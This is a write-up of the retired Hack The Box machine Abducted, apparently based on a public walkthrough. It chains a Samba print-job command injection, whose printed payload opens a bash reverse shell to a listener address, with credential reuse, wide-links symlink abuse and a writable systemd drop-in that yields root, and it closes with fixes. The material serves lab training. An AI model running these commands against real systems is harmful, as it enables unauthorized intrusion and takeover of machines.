# Abducted — HackTheBox Writeup

**Platform:** Hack The Box · **OS:** Linux · **Difficulty:** Medium · Retired 05 Jun 2026

> Written from public sources after the machine retired — I did not record my own run of this box. Credit to [0xdf's Abducted walkthrough](https://0xdf.gitlab.io/2026/06/07/htb-abducted.html) for the research this write-up is based on. Flags are left out, per Hack The Box's rules. Replace example IPs and the listener address with your own.

---

## Summary

Abducted runs Samba. A command injection in the printing subsystem (CVE-2026-4480) — where the client-controlled print job name reaches the shell unescaped via `%J` — gives a foothold as `nobody`. An rclone backup config holds an obfuscated password that rclone decodes and that is reused for `scott`. `scott` owns a share configured with wide links that runs as `marcus`, so a symlink into `marcus`'s home drops an SSH key. `marcus` is in a group that can write the `smbd` systemd drop-in directory and a polkit rule lets them reload/restart the service, so an `ExecStartPre` that builds a SetUID bash gives root.

| Stage | Technique |
|---|---|
| Foothold | Samba print-subsystem command injection (CVE-2026-4480) → `nobody` |
| User 1 | rclone `reveal` on obscured password → reused for `scott` |
| User 2 | Samba wide-links share running as `marcus` → SSH key drop |
| Root | Writable `smbd` drop-in + polkit restart → `ExecStartPre` SetUID bash |

---

## Recon

```bash
nmap -p- --min-rate 10000 10.129.x.x
```

SSH (22), NetBIOS (139), SMB (445). `smbclient -L` lists an `HP-Reception` **printer** share (guest-accessible), plus `projects` and `transfer` (both deny guest). `rpcclient` shows one user, `scott`.

## Foothold — Samba printing command injection (CVE-2026-4480)

CVE-2026-4480: Samba passes the client-controlled print job description to the `print command` via `%J` without escaping shell metacharacters (it only swaps single quotes for underscores). The print command becomes roughly `cat <spoolfile> | sh`, so a file named `|bash` makes the job name a pipe into bash:

```bash
echo 'bash -i >& /dev/tcp/10.10.x.x/443 0>&1' > '|bash'
smbclient //10.129.x.x/HP-Reception -N -c 'print "|bash"'
```

Shell as `nobody`. (The box creator released a Python PoC the same day.)

## User 1 — rclone obscured password

`/opt/offsite-backup` has a `sync.sh` and `rclone.conf`. The config holds an obscured password; rclone can reveal it:

```bash
rclone reveal <obscured-string>
```

It doesn't work for `marcus`, but it is reused for `scott` (SSH or `su`).

## User 2 — Samba wide-links to marcus

`/etc/samba/shares.conf` shows the `transfer` share: only `scott` may authenticate, it runs **as `marcus`** (`force user`), and `wide links = yes` with `allow insecure wide links = yes` globally. Wide links let a symlink point outside the share. Create a symlink to `marcus`'s home inside the share path, then reach it over SMB as `scott` — now acting as `marcus` — and drop an SSH key:

```bash
cd /srv/transfer && ln -s /home/marcus
smbclient //10.129.x.x/transfer -U scott -c 'cd marcus; mkdir .ssh; put mykey.pub marcus/.ssh/authorized_keys'
ssh -i mykey marcus@10.129.x.x
```

## Root — smbd drop-in + polkit

`marcus` is in `operators`, the group owning `/etc/systemd/system/smbd.service.d/` (`drwxrws---`). A polkit rule (`49-smbd-operators.rules`) lets `operators` reload the systemd daemon and restart `smbd`. systemd merges `.conf` drop-ins as overrides, so add an `ExecStartPre` that makes a SetUID bash, then reload and restart:

```bash
cd /etc/systemd/system/smbd.service.d
printf '[Service]\nExecStartPre=-/bin/bash -c "cp /bin/bash /tmp/rb; chmod 6777 /tmp/rb"\n' > rb.conf
systemctl daemon-reload && systemctl restart smbd
/tmp/rb -p   # euid root
```

Read `root.txt`.

## How to fix it

- Patch Samba to the CVE-2026-4480 fix and avoid passing `%J` to a shell `print command`.
- Don't store reversible/obscured credentials in rclone configs and don't reuse them across accounts.
- Disable `wide links` / `allow insecure wide links`; following symlinks out of a share path is a file-disclosure and write primitive.
- Never make a systemd drop-in directory group-writable, and scope polkit grants so an unprivileged group can't restart a service whose overrides it controls.
